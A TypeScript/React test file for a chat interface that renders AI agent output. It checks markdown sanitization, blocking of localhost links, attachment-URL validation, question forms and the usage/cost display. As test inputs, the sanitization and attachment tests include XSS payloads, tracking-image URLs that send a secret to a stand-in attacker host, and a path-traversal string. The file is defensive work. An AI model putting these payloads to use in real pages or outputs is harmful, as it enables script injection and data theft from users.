import { renderToStaticMarkup } from 'react-dom/server';
import { describe, expect, it } from 'vitest';
import { MessageResponse } from '@/components/ai-elements/message';
import { Reasoning, ReasoningContent, ReasoningTrigger } from '@/components/ai-elements/reasoning';
import type { TurnUsage } from '@/api/types';
import { CrashFallback, ErrorBoundary } from '@/components/error-boundary';
import { isOwnAttachment } from './MessageList';
import { QuestionCard } from './QuestionCard';
import { type ToolPart, toolCallState } from './ToolCall';
import { ESTIMATE_NOTE, tokensSummary, TurnUsageLine, usageParts, workedText } from './TurnUsageLine';

const CHAT = 'c0ffee00-0000-4000-8000-000000000001';

describe('markdown from the model', () => {
  const render = (markdown: string): string => renderToStaticMarkup(<MessageResponse>{markdown}</MessageResponse>);

  it('renders ordinary markdown', () => {
    const html = render('# Title\n\nSome **bold** text and `code`.');
    expect(html).toContain('Title');
    expect(html).toContain('bold');
  });

  it('never emits script tags, event handlers or javascript: links', () => {
    const html = render(
      [
        '<script>alert("x")</script>',
        '<img src="x" onerror="alert(1)">',
        '<iframe src="https://example.com"></iframe>',
        '<a href="javascript:alert(1)">raw link</a>',
        '[markdown link](javascript:alert(2))',
        '<div onclick="alert(3)" style="position:fixed">overlay</div>',
        '![tracking pixel](https://attacker.example/pixel.png?leak=secret)',
        '<img src="https://attacker.example/raw.png">',
        '![inline](data:image/png;base64,AAAA)',
      ].join('\n\n'),
    );
    expect(html).not.toMatch(/<script/i);
    expect(html).not.toMatch(/<iframe/i);
    expect(html).not.toMatch(/onerror\s*=/i);
    expect(html).not.toMatch(/onclick\s*=/i);
    expect(html).not.toMatch(/href\s*=\s*"javascript:/i);
    expect(html).not.toMatch(/style\s*=/i);
    // No image is ever loaded from model output: it could carry data out in its URL.
    expect(html).not.toMatch(/<img/i);
    expect(html).not.toContain('attacker.example');
    // The harmless text around the dangerous markup is still shown.
    expect(html).toContain('overlay');
    expect(html).toContain('markdown link');
  });
});

describe('links to this computer in model output', () => {
  const render = (markdown: string): string => renderToStaticMarkup(<MessageResponse>{markdown}</MessageResponse>);

  it('are shown as text, because the session cookie would follow them to a sandbox preview port', () => {
    const html = render(
      ['[open](http://localhost:40827/api/x)', '[b](http://LOCALHOST:1/api)', '[c](http://127.0.0.1:40827/)', '[d](http://2130706433/)', '[e](http://[::1]:9/)', '<a href="http://localhost:5/api">raw</a>'].join('\n\n'),
    );
    // Streamdown renders a link as a button carrying the address; none is left for these.
    expect(html).not.toMatch(/<a\b|data-href|href=/i);
    expect(html).toContain('open');
  });

  it('leaves ordinary links alone', () => {
    expect(render('[docs](https://example.com/localhost)')).toContain('data-href="https://example.com/localhost"');
  });
});

describe('isOwnAttachment', () => {
  it('accepts only attachment URLs of the same chat', () => {
    expect(isOwnAttachment({ url: `/api/chats/${CHAT}/attachments/0f0f0f0f-0000-4000-8000-00000000000a` }, CHAT)).toBe(true);
    for (const url of [
      'https://example.com/a.png',
      'data:image/png;base64,AAAA',
      'javascript:alert(1)',
      `/api/chats/other/attachments/0f0f0f0f-0000-4000-8000-00000000000a`,
      `/api/chats/${CHAT}/attachments/../../../session`,
      `/api/chats/${CHAT}/attachments/`,
    ]) {
      expect(isOwnAttachment({ url }, CHAT)).toBe(false);
    }
  });
});

describe('reasoning', () => {
  const render = (isStreaming: boolean): string =>
    renderToStaticMarkup(
      <Reasoning isStreaming={isStreaming}>
        <ReasoningTrigger />
        <ReasoningContent>because</ReasoningContent>
      </Reasoning>,
    );

  it('is collapsed for a finished turn and open while it streams', () => {
    expect(render(false)).toContain('aria-expanded="false"');
    expect(render(true)).toContain('aria-expanded="true"');
  });
});

describe('question form', () => {
  const part = (toolCallId: string): ToolPart => ({
    type: 'dynamic-tool',
    toolName: 'askUserQuestions',
    toolCallId,
    state: 'input-available',
    input: {
      questions: [
        { id: 'q', question: 'First?', options: [{ id: 'yes', label: 'Yes' }, { id: 'no', label: 'No' }] },
        { id: 'r', question: 'Second?', options: [{ id: 'yes', label: 'Yes' }, { id: 'no', label: 'No' }] },
      ],
    },
  });
  const html = renderToStaticMarkup(
    <>
      <QuestionCard mode="open" onAnswer={() => Promise.resolve()} part={part('call-1')} />
      <QuestionCard mode="open" onAnswer={() => Promise.resolve()} part={part('call-2')} />
    </>,
  );
  const values = (attribute: string): string[] => [...html.matchAll(new RegExp(` ${attribute}="([^"]*)"`, 'g'))].map((match) => match[1] ?? '');

  it('gives every option its own id, with its label pointing at it', () => {
    const ids = values('id');
    expect(ids).toHaveLength(8);
    expect(new Set(ids).size).toBe(8);
    expect(values('for')).toEqual(ids);
  });

  it('keeps each question in its own radio group, across questions and across cards', () => {
    const names = values('name');
    expect(names).toHaveLength(8);
    expect(new Set(names).size).toBe(4);
  });
});

describe('crash fallback', () => {
  it('is an alert with a reload button', () => {
    const html = renderToStaticMarkup(<CrashFallback region="The conversation" />);
    expect(html).toContain('role="alert"');
    expect(html).toContain('The conversation could not be shown');
    expect(html).toMatch(/<button[^>]*>.*Reload<\/button>/);
  });

  it('switches to the fallback without keeping the error', () => {
    expect(ErrorBoundary.getDerivedStateFromError()).toEqual({ crashed: true });
  });
});

describe('toolCallState', () => {
  it('only calls a tool "running" while its turn is', () => {
    expect(toolCallState({ state: 'input-available' }, true)).toBe('running');
    expect(toolCallState({ state: 'input-available' }, false)).toBe('unfinished');
    expect(toolCallState({ state: 'output-available' }, false)).toBe('done');
    expect(toolCallState({ state: 'output-error' }, true)).toBe('failed');
  });
});

describe('what a reply took', () => {
  const usage: TurnUsage = {
    id: 't',
    assistantMessageId: 'a',
    status: 'completed',
    agentId: 'claude-code',
    modelId: 'claude-sonnet-5-5',
    inputTokens: 1240,
    outputTokens: 3105,
    cacheReadTokens: 41_200,
    cacheWriteTokens: 2655,
    usageCostMicroUsd: 84_000,
    chargedMicroUsd: 500_000,
    startedAt: '2026-12-22T12:00:00.000Z',
    finishedAt: '2026-12-22T12:02:17.000Z',
    activeMs: 72_000,
    waitingMs: 65_000,
    firstOutputMs: 2100,
    sandboxReadyMs: 900,
    sandboxCreated: true,
    requestedModelId: null,
    runtime: null,
  };
  const none = { inputTokens: null, outputTokens: null, cacheReadTokens: null, cacheWriteTokens: null, usageCostMicroUsd: null };
  const render = (value: TurnUsage): string => renderToStaticMarkup(<TurnUsageLine usage={value} />);

  it('says how long the agent worked, without the time spent waiting for an answer', () => {
    expect(workedText(usage)).toBe('Worked for 1m 12s');
    expect(usageParts(usage)).toContain('Waited 1m 05s for your answer, not counted as work');
  });

  it('says how a reply that did not complete ended', () => {
    expect(workedText({ ...usage, status: 'cancelled' })).toBe('Stopped after 1m 12s');
    expect(workedText({ ...usage, status: 'failed' })).toBe('Failed after 1m 12s');
    expect(workedText({ ...usage, status: 'interrupted' })).toBe('Interrupted after 1m 12s');
    expect(workedText({ ...usage, status: 'failed', activeMs: null })).toBe('Failed');
    expect(workedText({ ...usage, activeMs: null })).toBe('Working time unknown');
  });

  it('adds up all four kinds of token behind one button, closed at first and described in full', () => {
    expect(tokensSummary(usage)).toBe('48.2k tokens');
    const html = render(usage);
    expect(html.match(/<button/g)).toHaveLength(1);
    expect(html).toContain('aria-expanded="false"');
    expect(html).toContain('48.2k tokens · est. $0.0840');
    expect(html).toContain('input 1,240, cache read 41,200, cache write 2,655, output 3,105');
    expect(html).toContain(ESTIMATE_NOTE);
    // The amount held against the limit is not what the reply cost.
    expect(html).not.toContain('0.5000');
  });

  it('calls a missing value unknown and never counts it as zero', () => {
    expect(tokensSummary({ ...usage, ...none })).toBe('tokens unknown');
    expect(render({ ...usage, ...none })).toContain('cost unknown');
    expect(render({ ...usage, ...none })).toContain('Tokens not reported');
    // A sum without one of its parts is only a lower bound.
    expect(tokensSummary({ ...usage, cacheWriteTokens: null })).toBe('at least 45.5k tokens');
    expect(usageParts({ ...usage, cacheWriteTokens: null }).join(' ')).toContain('cache write unknown');
    expect(tokensSummary({ ...usage, inputTokens: 0, outputTokens: 0, cacheReadTokens: 0, cacheWriteTokens: 0 })).toBe('0 tokens');
  });

  it('is not shown while the turn runs or waits', () => {
    expect(render({ ...usage, status: 'running' })).toBe('');
    expect(render({ ...usage, status: 'awaiting_answer' })).toBe('');
  });
});
